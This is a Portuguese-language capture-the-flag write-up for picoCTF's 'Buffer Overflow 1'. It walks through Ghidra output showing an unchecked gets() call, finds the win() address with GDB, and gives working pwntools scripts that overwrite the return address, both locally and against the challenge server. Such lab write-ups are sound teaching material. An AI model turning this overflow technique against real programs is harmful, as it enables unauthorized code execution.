# Write-up: Buffer Overflow 1 (picoCTF)

## Introdução

Este é o write-up do desafio de pwn **Buffer Overflow 1**, disponível na academy do picoCTF.

## Análise com o Ghidra

O primeiro passo foi abrir o binário no Ghidra. Na função `main`, encontrei o seguinte trecho:

```c
/* WARNING: Function: __x86.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */
/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

undefined4 main(void)

{
  __gid_t __rgid;
  
  setvbuf(_stdout,(char *)0x0,2,0);
  __rgid = getegid();
  setresgid(__rgid,__rgid,__rgid);
  puts("Please enter your string: ");
  vuln();
  return 0;
}
```

Em seguida, entrei na função `vuln`, chamada pela `main`:

```c
/* WARNING: Function: __x86.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */

void vuln(void)

{
  uint param1;
  char local_2c [36];
  
  gets(local_2c);
  param1 = get_return_address();
  printf("Okay, time to return... Fingers Crossed... Jumping to 0x%x\n",param1);
  return;
}
```

Percebi que não havia nenhum tratamento para limitar a quantidade de dados que eu podia inserir no `gets`, o que caracteriza a vulnerabilidade de buffer overflow.

## Localizando o endereço da função win

Notei que, se eu inserisse 36 bytes de lixo seguidos pelo endereço da função `win`, poderia redirecionar a execução para ela. Para descobrir esse endereço, usei o GDB com o comando:

```
info functions win
```

O retorno foi:

```
0x080491e6  win
```

## Primeira tentativa (39 bytes)

Com o endereço em mãos, testei o seguinte script:

```python
from pwn import *
p = process("./vuln")
payload = b"A" * 39 + p32(0x080491e6)
p.sendline(payload)
```

Essa tentativa não funcionou.

## Ajustando o offset

Tentei novamente com 40 bytes, considerando o EBP salvo (4 bytes) — o registrador que funciona como uma espécie de referência, usado para que o ponteiro que se move entre os endereços não perca a posição inicial da pilha.

Depois disso, analisei a função `get_return_address`:

```c
undefined4 get_return_address(void)

{
  int unaff_EBP;
  
  return *(undefined4 *)(unaff_EBP + 4);
}
```

Percebi que ela somava mais 4 bytes ao endereço, ou seja, não apontava diretamente para o EBP salvo, e sim para um endereço um passo à frente dele. Com isso, testei o script com 44 bytes:

```python
from pwn import *
p = process("./vuln")
payload = b"A" * 44 + p32(0x080491e6)
p.sendline(payload)
```

Dessa forma, funcionou localmente.

## Execução remota e obtenção da flag

Por fim, ajustei o script para se conectar remotamente ao servidor disponibilizado pela plataforma:

```python
from pwn import *
p = remote("chatelaine.cylabacademy.net", 10805)
payload = b"A" * 44 + p32(0x080491e6)
p.sendline(payload)
print(p.recvall().decode())
```

E obtive a flag.
